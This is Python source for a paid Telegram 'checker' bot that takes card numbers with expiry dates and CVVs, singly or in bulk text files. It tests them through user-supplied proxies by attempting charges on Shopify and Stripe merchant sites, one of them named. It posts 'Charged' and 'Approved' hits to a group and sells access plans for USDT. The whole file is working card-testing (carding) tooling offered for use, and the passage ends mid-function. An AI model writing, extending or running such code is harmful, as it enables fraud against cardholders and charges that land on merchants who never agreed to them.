async def run_shopify_single(event, uid, card, sites, require_gateway=None, preferred_site=None):
    proxies = get_proxies_for_check(uid, "shopify")
    if not proxies: await event.respond(premium_emoji("❌ Please add proxies first using /addpxy"), parse_mode='html'); return
    if not deduct_credits(uid, 1): await event.respond(premium_emoji("❌ Not enough credits."), parse_mode='html'); return

    reply_target = event.chat_id if event.chat_id else uid
    is_stripe_mode = bool(require_gateway and require_gateway.lower() == "stripe")
    prefer_shopify = not is_stripe_mode
    title_label = "Stripe" if is_stripe_mode else (require_gateway if require_gateway else "Shopify")
    start_time = time.time()
    sm = None

    try:
        sm = await event.respond(premium_emoji(f"⚡ <b>Checking Card ({_escape(title_label)})...</b>\n\n💳 <code>{_escape(card)}</code>"), parse_mode='html')

        r = None
        if is_stripe_mode:
            stripe_candidates = [(s, 3) for s in STRIPE_SITES]
            head_sites = stripe_candidates[:3]
            extra_sites = random.sample(stripe_candidates[3:], k=min(2, len(stripe_candidates[3:])))
            last_non_error = None
            for st_site, shift_val in head_sites + extra_sites:
                attempt = await single_attempt_request(
                    card, [st_site], proxies, 0, attempt_shift=shift_val,
                    require_gateway=None, preferred_site=st_site, prefer_shopify=False
                )
                msg_up = str(attempt.get('message') or '').upper()
                gate_up = str(attempt.get('gateway') or '').upper()
                if attempt.get('status') == 'Charged':
                    r = attempt
                    break
                if 'STRIPE' in gate_up or 'STRIPE' in msg_up:
                    r = attempt
                    if attempt.get('status') in ('Approved', 'Dead'):
                        break
                elif attempt.get('status') in ('Approved', 'Dead'):
                    last_non_error = attempt
                elif r is None:
                    r = attempt
                await asyncio.sleep(0.03)

            if r is not None and 'STRIPE' not in str(r.get('gateway') or '').upper() and last_non_error is not None:
                r = last_non_error
            if r is not None:
                r['gateway'] = 'Stripe'
        else:
            fallback_any = None
            for shift in range(4):
                attempt = await single_attempt_request(
                    card, sites, proxies, 0, attempt_shift=shift,
                    require_gateway=require_gateway, preferred_site=preferred_site if shift == 0 else None,
                    prefer_shopify=prefer_shopify
                )
                r = attempt
                msg_up = str(attempt.get('message') or '').upper()
                if attempt.get('status') == 'Charged':
                    break
                if attempt.get('status') != 'Error':
                    fallback_any = attempt
                    if 'SKIP_GATEWAY' not in msg_up:
                        break
                elif fallback_any is None:
                    fallback_any = attempt
                await asyncio.sleep(0.03)

            if fallback_any is not None and (r is None or r.get('status') == 'Error'):
                r = fallback_any

        if r is None:
            r = {'status': 'Error', 'message': 'NO_RESPONSE', 'card': card, 'site': '-'}

        elapsed = time.time() - start_time

        try:
            if sm: await sm.delete()
        except: pass

        if should_skip_single(uid, r.get('message'), require_gateway=require_gateway):
            return

        await save_user_stats(uid, success=(r['status'] in ['Charged', 'Approved']))
        checker_name = await get_checker_mention(uid)
        gw = normalize_gateway(r.get('gateway', title_label), stripe_mode=is_stripe_mode, prefer_shopify=prefer_shopify)
        pr = r.get('price', '1.20 USD')
        display_msg = format_response_for_user(uid, r.get('message'))

        if r['status'] == 'Charged':
            await send_hit_to_group(uid, card, display_msg, gw, 'Charged', pr, title=gw)
            await send_check_result(reply_target, card, 'Charged', display_msg, gw, pr, elapsed, checker_name, title=gw)
        elif r['status'] == 'Approved':
            await send_hit_to_group(uid, card, display_msg, gw, 'Approved', pr, title=gw)
            await send_check_result(reply_target, card, 'Approved', display_msg, gw, pr, elapsed, checker_name, title=gw)
        elif r['status'] == 'Error':
            await send_check_result(reply_target, card, 'Error', display_msg, gw, pr, elapsed, checker_name, title=gw)
        else:
            await send_check_result(reply_target, card, 'Dead', display_msg, gw, pr, elapsed, checker_name, title=gw)

    except Exception as e:
        logging.warning(f"run_shopify_single error: {e}")
        try:
            if sm: await sm.delete()
        except: pass

async def run_shopify_mass(event, uid, sites, cards, require_gateway=None, gateway_label="Shopify", cmd_tag="/msh"):
    plan = get_user_plan(uid); mass_limit = get_mass_limit(uid)
    if mass_limit == 0:
        await event.respond(premium_emoji(f"❌ Your plan ({_escape(plan)}) does not support Mass Check."), parse_mode='html')
        return
    if len(cards) > mass_limit: cards = cards[:mass_limit]
    proxies = get_proxies_for_check(uid, "shopify")
    if not proxies:
        await event.respond(premium_emoji("❌ Please add proxies first using /addpxy"), parse_mode='html')
        return
    if not cards:
        await event.respond(premium_emoji("No cards."), parse_mode='html')
        return

    active_sites = list(sites)
    random.shuffle(active_sites)

    reply_target = event.chat_id if event.chat_id else uid
    session_id = f"{uid}_{int(time.time())}"
    MASS_SESSIONS[session_id] = {"stop": False, "uid": uid}
    ar = {'charged': [], 'approved': [], 'dead': [], 'error': [], 'total': len(cards), 'checked': 0, 'uid': uid, 'start_time': time.time(), 'session_id': session_id}
    is_stripe_mass = bool(require_gateway and require_gateway.lower() == "stripe")
    prefer_shopify = not is_stripe_mass

    lu = [time.time()]
    sm = await event.respond(await build_mass_progress(ar, plan, gateway=gateway_label, cmd_tag=cmd_tag), buttons=get_mass_keyboard(), parse_mode='html')

    q = asyncio.Queue()
    for c in cards: q.put_nowait(c)

    worker_count = max(4, get_worker_count(uid))
    st_idx = [0]

    async def worker(worker_id):
        while not q.empty():
            if MASS_SESSIONS.get(session_id, {}).get("stop"): break
            try: c = q.get_nowait()
            except: break

            try:
                pref = None
                if is_stripe_mass and active_sites:
                    cur_i = st_idx[0]
                    st_idx[0] += 1
                    pref = active_sites[cur_i % len(active_sites)]
                r = await check_card_worker(
                    c, active_sites, proxies, worker_id,
                    require_gateway=require_gateway, preferred_site=pref, prefer_shopify=prefer_shopify
                )
                if is_stripe_mass:
                    r['gateway'] = 'Stripe'
            except Exception:
                ar['checked'] += 1
                ar['error'].append({'status': 'Error', 'message': 'WORKER_EXC', 'card': c, 'site': '-'})
                continue

            ar['checked'] += 1
            gw = normalize_gateway(r.get('gateway', gateway_label), stripe_mode=is_stripe_mass, prefer_shopify=prefer_shopify)
            pr = r.get('price', '1.20 USD')

            if r['status'] in ['Charged', 'Approved']:
                ar['charged'].append(r) if r['status'] == 'Charged' else ar['approved'].append(r)
                await send_hit_to_group(uid, r['card'], r['message'], gw, r['status'], pr, title=gw)
                try:
                    bin_num = r['card'].split('|')[0][:6]
                    bin_info = await get_bin_info(r['card'].split('|')[0])
                    brand, ctype, level, bank, country, ccode, flag = bin_info
                    p_disp = _escape(format_price_display(pr))
                    status_badge = "Charged 🧃✨" if r['status'] == 'Charged' else "Approved 🌟🎀"
                    hit_text = (
                        f"<b>{_escape(gw)} ({_escape(cmd_tag)})</b> ✨\n\n"
                        f"<b>Card :</b> <code>{_escape(r['card'])}</code>\n"
                        f"<b>Status :</b> {status_badge}\n"
                        f"<b>Response :</b> <code>{_escape(r['message'])}</code>\n"
                        f"<b>Gate :</b> {_escape(gw)} • {p_disp}\n\n"
                        f"<b>Bin :</b> <code>{_escape(bin_num)}</code>\n"
                        f"<b>Country :</b> {_escape(country)} {_escape(flag)}\n"
                        f"<b>Issuer :</b> {_escape(bank)}\n"
                        f"<b>Type :</b> {_escape(brand)} - {_escape(ctype)} - {_escape(level)}\n\n"
                        f"<b>Proxy :</b> Live ☁️\n"
                        f"<b>Owner :</b> {owner_link()}"
                    )
                    await bot.send_message(reply_target, premium_emoji(hit_text), parse_mode='html', link_preview=False)
                except: pass
            elif r['status'] == 'Error':
                ar['error'].append(r)
            else:
                ar['dead'].append(r)

            now = time.time()
            if now - lu[0] >= 3.5 or ar['checked'] == ar['total']:
                lu[0] = now
                try: await sm.edit(await build_mass_progress(ar, plan, gateway=gateway_label, cmd_tag=cmd_tag), buttons=get_mass_keyboard(), parse_mode='html')
                except: pass

    ws = [asyncio.create_task(worker(i)) for i in range(worker_count)]
    await asyncio.gather(*ws)
    MASS_SESSIONS.pop(session_id, None)

    result = (
        f"✅ <b>Mass Check Complete ({_escape(cmd_tag)})</b>\n"
        f"────────────\n"
        f"📊 Total ➳ {ar['total']}\n"
        f"🧃 Charged ➳ {len(ar['charged'])}\n"
        f"🌟 Live ➳ {len(ar['approved'])}\n"
        f"🚫 Dead ➳ {len(ar['dead'])}\n"
        f"⚠️ Errors ➳ {len(ar['error'])}\n"
        f"────────────\n"
        f"👑 Plan ➳ {_escape(plan)}"
    )
    try: await sm.delete()
    except: pass

    result_file_path = None
    try:
        result_file_path = build_mass_result_file(ar, session_id)
        await event.respond(premium_emoji(result), file=result_file_path, parse_mode='html', link_preview=False)
    except Exception:
        await event.respond(premium_emoji(result), parse_mode='html', link_preview=False)
    finally:
        if result_file_path and os.path.exists(result_file_path):
            try: os.remove(result_file_path)
            except: pass

# ---------- UI BUILDERS ----------
def build_main_menu_text(user_id, sender=None):
    plan = get_user_plan(user_id)
    access = "Trial" if plan == "Free" else plan
    credits = get_credits(user_id)
    credits_display = "∞ Unlimited" if (plan == "Root" or credits >= 100000) else f"{credits:,}"
    try:
        if sender and sender.username: name_line = format_username(username=sender.username)
        elif sender and sender.first_name: name_line = format_username(user_id=user_id, display=sender.first_name)
        else: name_line = format_username(user_id=user_id, display="User")
    except Exception: name_line = format_username(user_id=user_id, display="User")
    uf = load_json_file(f"user_{user_id}.json", {}); reg = uf.get("registered_at", ""); joined = reg[:10] if reg else datetime.now().strftime("%Y-%m-%d")
    text = (f"{BOT_ICON} <b>Welcome to Bark Bot ✅</b>\n────────────\nUser ➳ <b>{name_line}</b>\nUser ID ➳ <code>{user_id}</code>\nAccess ➳ <b>{_escape(access)}</b>\nCredits ➳ <b>{_escape(credits_display)}</b>\nJoined ➳ <b>{_escape(joined)}</b>\n────────────\nDev ➳ 🚩 <b>{dev_link()}</b>\nVersion ➳ <b>1.0</b>\n────────────\n<b>Type /help for all commands.</b>")
    return premium_emoji(text)

def get_main_keyboard(): return [[Button.inline("Gate", b"menu_gate", style="primary"), Button.inline("Buy", b"menu_buy", style="primary")], [Button.inline("Updates", b"menu_updates", style="primary"), Button.inline("Support", b"menu_support", style="primary")]]
def get_gate_menu_text(): return premium_emoji("<b>Gates Status:</b>\nAuth Gates ➳ <b>0</b>\nMass Gates ➳ <b>2</b>\nCharge Gates ➳ <b>2</b>\nHitter Gates ➳ <b>1</b>\n────────────\n<b>Select a Gate ➳ Category</b>")
def get_gate_menu_keyboard(): return [[Button.inline("Charge", b"gate_charge", style="primary"), Button.inline("Hitter", b"gate_hitter", style="danger")], [Button.inline("Back", b"main_menu", style="success")]]
def get_charge_menu_text(): return premium_emoji("<b>Select Charge Gate</b>\n────────────\n<b>Shopify •</b>\n<b>Stripe •</b>")
def get_charge_menu_keyboard(): return [[Button.inline("Shopify •", b"gate_shopify", style="primary")], [Button.inline("Back", b"menu_gate", style="success")]]
def get_shopify_gate_text(): return premium_emoji("<b>Gate ➳ Shopify & Stripe</b>\n────────────\n<b>Command ➳</b> <code>/sp cc|mm|yy|cvv</code> (Shopify)\n<b>Command ➳</b> <code>/st cc|mm|yy|cvv</code> (Stripe Only)\n<b>Command ➳</b> <code>/msh</code> reply to txt (Shopify Mass)\n<b>Command ➳</b> <code>/stms</code> reply to txt (Stripe Mass)\n────────────\n<b>Type ➳ Charge</b>")
def get_shopify_gate_keyboard(): return [[Button.inline("Back", b"gate_charge", style="success")]]
def get_hitter_menu_text(): return premium_emoji("<b>Select Hitter Gate</b>\n────────────\n<b>Commands ➳</b> <code>/stco</code> - stripe Chkout\n<b>Commands ➳</b> <code>/hit</code> - whop")
def get_hitter_menu_keyboard(): return [[Button.inline("Back", b"menu_gate", style="success")]]
def get_buy_menu_text():
    return premium_emoji(f"{BOT_ICON} <b>Buy Premium ✅</b>\n────────────\nAccess ➳ <b>Core ⭐</b>\nSpan ➳ <b>[1 Days]</b>\nCredits ➳ <b>1000</b>\nPrice ➳ <b>10 USDT</b>\n────────────\nAccess ➳ <b>Elite ⭐</b>\nSpan ➳ <b>[15 Days]</b>\nCredits ➳ <b>∞ Unlimited</b>\nPrice ➳ <b>15 USDT</b>\n────────────\nAccess ➳ <b>Root ⭐</b>\nSpan ➳ <b>[30 Days]</b>\nCredits ➳ <b>∞ Unlimited</b>\nPrice ➳ <b>30 USDT</b>\n────────────\nDev ➳ 🏪 <b>{dev_link()}</b>")
def get_buy_menu_keyboard(): return [[Button.inline("Core ⭐", b"buy_core", style="primary"), Button.inline("Elite ⭐", b"buy_elite", style="primary")], [Button.inline("Root ⭐", b"buy_root", style="danger")], [Button.inline("Back", b"main_menu", style="success")]]

# ---------- BOT INIT ----------
bot = TelegramClient('checker_bot', API_ID, API_HASH)

@bot.on(events.NewMessage(pattern='/start'))
async def start(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): await event.reply(premium_emoji("🚫 <b>You are banned.</b>"), parse_mode='html'); return
    if await check_bot_status(event): await event.reply(premium_emoji("🔴 <b>Bot is OFF.</b>"), parse_mode='html'); return
    if not await is_user_joined(uid):
        text = premium_emoji("<b>Access Locked ⭐</b>\n────────────\n<b>⭐ Join All Three to Unlock</b>\n<b>🔗 Logs ➳ Checker Logs</b>\n<b>🔗 Hits ➳ Checker Hits</b>\n<b>🔗 Group ➳ Checker Chat</b>\n────────────\n<b>🔗 All Features Restricted</b>")
        kb = get_force_join_keyboard()
        if os.path.exists(WELCOME_IMAGE_PATH): await event.reply(text, file=WELCOME_IMAGE_PATH, buttons=kb, parse_mode='html')
        else: await event.reply(text, buttons=kb, parse_mode='html')
        return
    try:
        s = await event.get_sender(); username = getattr(s, "username", None) or f"user_{uid}"
    except Exception: s, username = None, f"user_{uid}"
    await create_user_if_not_exists(uid, username); text = build_main_menu_text(uid, s)
    if os.path.exists(WELCOME_IMAGE_PATH): await event.reply(text, file=WELCOME_IMAGE_PATH, buttons=get_main_keyboard(), parse_mode='html')
    else: await event.reply(text, buttons=get_main_keyboard(), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/broadcast\b'))
async def broadcast_command(event):
    uid = resolve_actor_id(event)
    if not is_admin(uid): return
    custom_txt = ""
    if event.is_reply:
        rm = await event.get_reply_message()
        if rm and rm.file and (rm.file.name or "").lower().endswith(".txt"):
            fp = None
            try:
                fp = await rm.download_media()
                if fp and os.path.exists(fp):
                    with open(fp, "r", encoding="utf-8", errors="ignore") as f:
                        custom_txt = f.read().strip()
            finally:
                if fp and os.path.exists(fp):
                    try: os.remove(fp)
                    except: pass
        elif rm and rm.text:
            custom_txt = rm.text.strip()
    if not custom_txt:
        parts = event.message.text.split(None, 1)
        if len(parts) > 1:
            custom_txt = parts[1].strip()
    if not custom_txt:
        await event.reply(premium_emoji("Usage: Reply to a <code>.txt</code> file or message with <code>/broadcast</code>, or send <code>/broadcast Bot start Now.</code>"), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji("📢 Sending broadcast to bot users..."), parse_mode='html')
    count = await broadcast_custom_message_to_users(custom_txt)
    await status_msg.edit(premium_emoji(f"✅ Broadcast sent to <b>{count}</b> users."), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/help\b'))
async def help_command(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    admin_section = (
        "\n────────────\n"
        "👑 <b>Admin Commands:</b>\n"
        "🔑 <code>/key amount plan [time] [unit]</code> — Generate Keys\n"
        "📢 <code>/broadcast</code> (Reply .txt/msg) — Notify Bot Users\n"
        "🟢 <code>/bot on</code> / 🔴 <code>/bot off</code> — Toggle Bot\n"
        "🚫 <code>/ban user_id</code> / ✅ <code>/unban user_id</code>"
    ) if is_admin(uid) else ""

    text = premium_emoji(
        f"{BOT_ICON} <b>Bot Commands Guide 📋</b>\n"
        f"────────────\n"
        f"💳 <b>Checker Commands:</b>\n"
        f"⚡ <code>/sp cc|mm|yy|cvv</code> — Single Card Check (Shopify)\n"
        f"💠 <code>/st cc|mm|yy|cvv</code> — Single Card Check (Stripe)\n"
        f"🔥 <code>/msh</code> (Reply .txt) — Mass Card Check (Shopify)\n"
        f"⚡ <code>/stms</code> (Reply .txt) — Mass Card Check (Stripe)\n"
        f"────────────\n"
        f"🌐 <b>Proxy Commands (Max {MAX_USER_PROXIES}):</b>\n"
        f"➕ <code>/addpxy</code> — Add Live Proxies\n"
        f"🔍 <code>/proxychk</code> — Check & Clean Dead Proxies\n"
        f"📦 <code>/getpxy</code> — View Saved Proxies\n"
        f"────────────\n"
        f"👤 <b>Account & Support:</b>\n"
        f"💎 <code>/info</code> — Account & Plan Details\n"
        f"⭐ <code>/plan</code> — View Available Plans\n"
        f"🔑 <code>/redeem KEY</code> — Activate Premium Key\n"
        f"📬 <code>/feedback</code> (Reply) — Send Feedback"
        f"{admin_section}\n"
        f"────────────\n"
        f"👑 <b>Owner ➳</b> {owner_link()}"
    )
    await event.reply(text, parse_mode='html', link_preview=False)

@bot.on(events.NewMessage(pattern=r'^/info\b'))
async def info_command(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    sender = None
    try: sender = await bot.get_entity(uid)
    except: pass
    try:
        if sender and getattr(sender, "username", None): name_line = format_username(username=sender.username)
        elif sender and getattr(sender, "first_name", None): name_line = format_username(user_id=uid, display=sender.first_name)
        else: name_line = format_username(user_id=uid, display="User")
    except Exception: name_line = format_username(user_id=uid, display="User")
    plan = get_user_plan(uid)
    access = "TRIAL" if plan == "Free" else plan.upper()
    uf = load_json_file(f"user_{uid}.json", {}); joined = (uf.get("registered_at", "") or datetime.now().isoformat())[:10]
    plans = load_json_file(USER_PLANS_FILE, {}); pinfo = plans.get(str(uid), {})
    p_at = pinfo.get("purchased_at", ""); purchased = p_at[:10] if p_at else (uf.get("registered_at", "")[:10] or "-")
    exp = pinfo.get("expires_at", ""); ending = exp[:16].replace("T", " ") if exp else ("Unlimited" if plan == "Root" else "-")
    credits = get_credits(uid)
    credits_display = "∞ Unlimited" if (plan == "Root" or credits >= 100000) else f"{credits:,}"
    text = premium_emoji(f"[𐓷] <b>Account Info 💎</b>\n────────────\nUser : <b>{name_line}</b>\nUser ID : <code>{uid}</code>\nAccess : <b>{_escape(access)}</b>\nPurchased On : <b>{_escape(purchased)}</b>\nEnding On : <b>{_escape(ending)}</b>\nCredits : <b>{_escape(credits_display)}</b>\nJoined : <b>{_escape(joined)}</b>\n────────────\n⚡ Dev : <b>{dev_link()}</b>")
    await event.reply(text, parse_mode='html', link_preview=False)

@bot.on(events.NewMessage(pattern=r'^/plan\b'))
async def plan_command(event):
    await event.reply(premium_emoji("<b>Available Plans ⭐</b>\n────────────\n⭐ <b>Core</b> — Mass 1000 · 1 Day · 10 USDT\n⭐ <b>Elite</b> — Mass ∞ · 15 Days · 15 USDT\n⭐ <b>Root</b> — Mass ∞ · 30 Days · 30 USDT\n────────────\n<b>Contact:</b> " + dev_link()), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/feedback\b'))
async def feedback_cmd(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    has_reply = bool(getattr(event, "reply_to_msg_id", None) or getattr(event, "is_reply", False))
    if not has_reply:
        await event.reply(premium_emoji("📬 <b>Reply to an image or message with</b> <code>/feedback</code>"), parse_mode='html')
        return
    rm = await event.get_reply_message()
    if not rm:
        await event.reply(premium_emoji("❌ Target message not found."), parse_mode='html')
        return
    try:
        s = await bot.get_entity(uid)
        uname = getattr(s, "username", None) or f"user_{uid}"
    except:
        uname = f"user_{uid}"

    caption_text = (rm.text or "").strip()
    caption_part = f"\n💬 <b>Message :</b> <code>{_escape(caption_text[:500])}</code>" if caption_text else ""

    header = premium_emoji(
        f"📬 <b>New Feedback</b>\n"
        f"────────────\n"
        f"👤 <b>User :</b> {format_username(username=uname, user_id=uid, display=uname)}\n"
        f"🆔 <b>User ID :</b> <code>{uid}</code>"
        f"{caption_part}\n"
        f"────────────"
    )

    async with JSON_LOCK:
        fb = load_json_file(FEEDBACK_FILE, [])
        fb.append({
            'user_id': uid,
            'username': uname,
            'type': 'image' if rm.photo else ('file' if rm.file else 'text'),
            'text': caption_text,
            'timestamp': datetime.now().isoformat()
        })
        save_json_file(FEEDBACK_FILE, fb)

    sent = 0
    try:
        try:
            target_log = await bot.get_entity(LOGS_CHANNEL_ID)
        except Exception:
            target_log = "powardervel404"

        if rm.media:
            await bot.send_message(target_log, header, file=rm.media, parse_mode='html', link_preview=False)
        else:
            await bot.send_message(target_log, header, parse_mode='html', link_preview=False)
        sent += 1
    except Exception as e:
        logging.warning(f"feedback logs channel send failed → {LOGS_CHANNEL_ID}: {e}")

    for aid in ADMIN_IDS:
        try:
            if rm.media:
                await bot.send_message(aid, header, file=rm.media, parse_mode='html', link_preview=False)
            else:
                await bot.send_message(aid, header, parse_mode='html', link_preview=False)
            sent += 1
        except Exception as e:
            logging.warning(f"feedback admin send failed → {aid}: {e}")

    if sent:
        await event.reply(premium_emoji("✅ <b>Feedback sent to Logs Channel!</b>"), parse_mode='html')
    else:
        await event.reply(premium_emoji("❌ Failed to send feedback."), parse_mode='html')

@bot.on(events.CallbackQuery)
async def callback_router(event):
    uid = resolve_actor_id(event)
    answered = False
    try:
        data = event.data.decode('utf-8', errors='ignore')
        if await check_banned(event):
            await safe_answer(event, "Banned", alert=True)
            answered = True
            return

        if data == "verify_join":
            if not await is_user_joined(uid):
                await safe_answer(event, "❌ Join all three first!", alert=True)
                answered = True
                return
            await safe_answer(event, "✅ Verified!", alert=True)
            answered = True
            try:
                s = await bot.get_entity(uid); username = getattr(s, "username", None) or f"user_{uid}"
            except Exception: s, username = None, f"user_{uid}"
            await create_user_if_not_exists(uid, username); text = build_main_menu_text(uid, s)
            try: await event.delete()
            except: pass
            await event.respond(text, buttons=get_main_keyboard(), parse_mode='html')
            return

        if data == "main_menu":
            sender = None
            try: sender = await bot.get_entity(uid)
            except: pass
            text = build_main_menu_text(uid, sender)
            try: await event.edit(text, buttons=get_main_keyboard(), parse_mode='html')
            except: await event.respond(text, buttons=get_main_keyboard(), parse_mode='html')
            await safe_answer(event)
            answered = True
            return

        if data == "menu_gate":
            try: await event.edit(get_gate_menu_text(), buttons=get_gate_menu_keyboard(), parse_mode='html')
            except: await event.respond(get_gate_menu_text(), buttons=get_gate_menu_keyboard(), parse_mode='html')
            await safe_answer(event)
            answered = True
            return

        if data == "gate_charge":
            try: await event.edit(get_charge_menu_text(), buttons=get_charge_menu_keyboard(), parse_mode='html')
            except: await event.respond(get_charge_menu_text(), buttons=get_charge_menu_keyboard(), parse_mode='html')
            await safe_answer(event)
            answered = True
            return

        if data == "gate_shopify":
            try: await event.edit(get_shopify_gate_text(), buttons=get_shopify_gate_keyboard(), parse_mode='html')
            except: await event.respond(get_shopify_gate_text(), buttons=get_shopify_gate_keyboard(), parse_mode='html')
            await safe_answer(event)
            answered = True
            return

        if data == "gate_hitter":
            try: await event.edit(get_hitter_menu_text(), buttons=get_hitter_menu_keyboard(), parse_mode='html')
            except: await event.respond(get_hitter_menu_text(), buttons=get_hitter_menu_keyboard(), parse_mode='html')
            await safe_answer(event)
            answered = True
            return

        if data == "menu_buy":
            try: await event.edit(get_buy_menu_text(), buttons=get_buy_menu_keyboard(), parse_mode='html')
            except: await event.respond(get_buy_menu_text(), buttons=get_buy_menu_keyboard(), parse_mode='html')
            await safe_answer(event)
            answered = True
            return

        if data in ("buy_core", "buy_elite", "buy_root"):
            plans = {"buy_core": ("Core ⭐", "1 Days", "10 USDT"), "buy_elite": ("Elite ⭐", "15 Days", "15 USDT"), "buy_root": ("Root ⭐", "30 Days", "30 USDT")}
            name, span, price = plans[data]
            text = premium_emoji(f"{BOT_ICON} <b>Purchase ➳ {_escape(name)}</b>\n────────────\nSpan ➳ <b>{_escape(span)}</b>\nPrice ➳ <b>{_escape(price)}</b>\n────────────\n<b>Contact Dev to purchase:</b>\n➳ {dev_link()}")
            kb = [[Button.url("Contact Dev", f"https://t.me/{DEV_USERNAME}", style="success")], [Button.inline("Back", b"menu_buy", style="primary")]]
            try: await event.edit(text, buttons=kb, parse_mode='html')
            except: await event.respond(text, buttons=kb, parse_mode='html')
            await safe_answer(event)
            answered = True
            return

        if data == "mass_stop":
            stopped = 0
            for sid, sess in list(MASS_SESSIONS.items()):
                if sess.get("uid") == uid: sess["stop"] = True; stopped += 1
            if stopped: await safe_answer(event, "⛔ Stopping...", alert=True)
            else: await safe_answer(event, "No active session.", alert=True)
            answered = True
            return

        if data == "menu_updates":
            await safe_answer(event, "UPDATES coming soon", alert=True)
            answered = True
            return

        if data == "menu_support":
            await safe_answer(event, "SUPPORT coming soon", alert=True)
            answered = True
            return

        await safe_answer(event)
        answered = True
    except Exception as e:
        logging.warning(f"Callback error for user {uid}: {e}")
        if not answered:
            await safe_answer(event, "Action error, try again.", alert=False)

@bot.on(events.NewMessage(pattern=r'^/sp\s+'))
async def sp_command(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    if await check_bot_status(event): await event.reply(premium_emoji("Bot OFF."), parse_mode='html'); return
    cc_input = event.message.text.split(' ', 1)[1].strip(); cards = extract_cc(cc_input)
    if not cards: await event.reply(premium_emoji("❌ Invalid CC.\nUsage: <code>/sp cc|mm|yy|cvv</code>"), parse_mode='html'); return
    if not SHOPIFY_SITES: await event.reply(premium_emoji("❌ No sites configured."), parse_mode='html'); return
    await run_shopify_single(event, uid, cards[0], SHOPIFY_SITES)

@bot.on(events.NewMessage(pattern=r'^/st\s+'))
async def st_command(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    if await check_bot_status(event): await event.reply(premium_emoji("Bot OFF."), parse_mode='html'); return
    cc_input = event.message.text.split(' ', 1)[1].strip(); cards = extract_cc(cc_input)
    if not cards: await event.reply(premium_emoji("❌ Invalid CC.\nUsage: <code>/st cc|mm|yy|cvv</code>"), parse_mode='html'); return
    if not STRIPE_SITES: await event.reply(premium_emoji("❌ No Stripe sites configured."), parse_mode='html'); return
    await run_shopify_single(
        event, uid, cards[0], STRIPE_SITES,
        require_gateway="Stripe", preferred_site="https://stashclub.ca"
    )

@bot.on(events.NewMessage(pattern=r'^/msh\b'))
async def msh_command(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    if await check_bot_status(event): await event.reply(premium_emoji("Bot OFF."), parse_mode='html'); return

    if not event.is_reply:
        await event.reply(premium_emoji("❌ Reply to a .txt file with <code>/msh</code>"), parse_mode='html')
        return

    rm = await event.get_reply_message()
    fname = (rm.file.name if rm and rm.file and rm.file.name else "").lower()
    if not rm or not rm.file or not fname.endswith('.txt'):
        await event.reply(premium_emoji("❌ Please reply to a valid .txt file."), parse_mode='html')
        return

    msg = await event.reply(premium_emoji("⏳ Downloading and parsing file..."), parse_mode='html')
    fp = None

    try:
        fp = await rm.download_media()
        if not fp or not os.path.exists(fp):
            await msg.edit(premium_emoji("❌ File download failed (empty/unavailable media)."), parse_mode='html')
            return

        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()

        cards = extract_cc(content)

        if not cards:
            await msg.edit(premium_emoji("❌ No valid cards found in file.\nFormat should be: <code>cc|mm|yy|cvv</code>"), parse_mode='html')
            return

        if not SHOPIFY_SITES:
            await msg.edit(premium_emoji("❌ No sites configured."), parse_mode='html')
            return

        try: await msg.delete()
        except: pass

        await run_shopify_mass(event, uid, SHOPIFY_SITES, cards, require_gateway=None, gateway_label="Shopify", cmd_tag="/msh")

    except Exception as e:
        await msg.edit(premium_emoji(f"❌ Error reading file: <code>{_escape(str(e)[:120])}</code>"), parse_mode='html')
    finally:
        if fp and os.path.exists(fp):
            try: os.remove(fp)
            except: pass

@bot.on(events.NewMessage(pattern=r'^/stms\b'))
async def stms_command(event):
    uid = resolve_actor_id(event)
    if await check_banned(event): return
    if await check_bot_status(event): await event.reply(premium_emoji("Bot OFF."), parse_mode='html'); return

    if not event.is_reply:
        await event.reply(premium_emoji("❌ Reply to a .txt file with <code>/stms</code>"), parse_mode='html')
        return

    rm = await event.get_reply_message()
    fname = (rm.file.name if rm and rm.file and rm.file.name else "").lower()
    if not rm or not rm.file or not fname.endswith('.txt'):
        await event.reply(premium_emoji("❌ Please reply to a valid .txt file."), parse_mode='html')
        return

    msg = await event.reply(premium_emoji("⏳ Downloading and parsing file for Stripe Mass..."), parse_mode='html')
    fp = None

    try:
        fp = await rm.download_media()
        if not fp or not os.path.exists(fp):
            await msg.edit(premium_emoji("❌ File download failed (empty/unavailable media)."), parse_mode='html')
            return

        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()

        cards = extract_cc(content)

        if not cards:
            await msg.edit(premium_emoji("❌ No valid cards found in file.\nFormat should be: <code>cc|mm|yy|cvv</code>"), parse_mode='html')
            return

        if not STRIPE_SITES:
            await msg.edit(premium_emoji("❌ No Stripe sites configured."), parse_mode='html')
            return

        try: await msg.delete()
        except: pass

        await run_shopify_mass(event, uid, STRIPE_SITES, cards, require_gateway="Stripe", gateway_label="Stripe", cmd_tag="/stms")

    except Exception as e:
        await msg.edit(premium_emoji(f"❌ Error reading file: <code>{_escape(str(e)[:120])}</code>"), parse_mode='html')
    finally:
        if fp and os.path.exists(fp):
            try: os.remove(fp)
            except: pass

@bot.on(events.NewMessage(pattern=r'^/hit\s+'))
async def hit_command(event): await event.reply(premium_emoji("⚡ Whop /hit — plug your WhopCheckout logic here."), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/stco\s+'))
async def stco_command(event):
    if await check_banned(event): return
    if await check_bot_status(event): await event.reply(premium_emoji("Bot OFF."), parse_mode='html'); return
    await event.reply(premium_emoji("<b>Stripe Checkout</b> — coming soon."), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/jio\s+'))
async def jio_command(event): await event.reply(premium_emoji("⚡ Jio Recharge — plug your logic here."), parse_mode='html')

def parse_key_duration(args_list):
    duration_hours = 30.0 * 24.0
    span_label = "30 Days"
    if not args_list:
        return duration_hours, span_label

    cleaned_args = [w for w in args_list if str(w).strip().lower() not in ("for", "@")]
    if not cleaned_args:
        return duration_hours, span_label

    tail = " ".join(cleaned_args).strip()
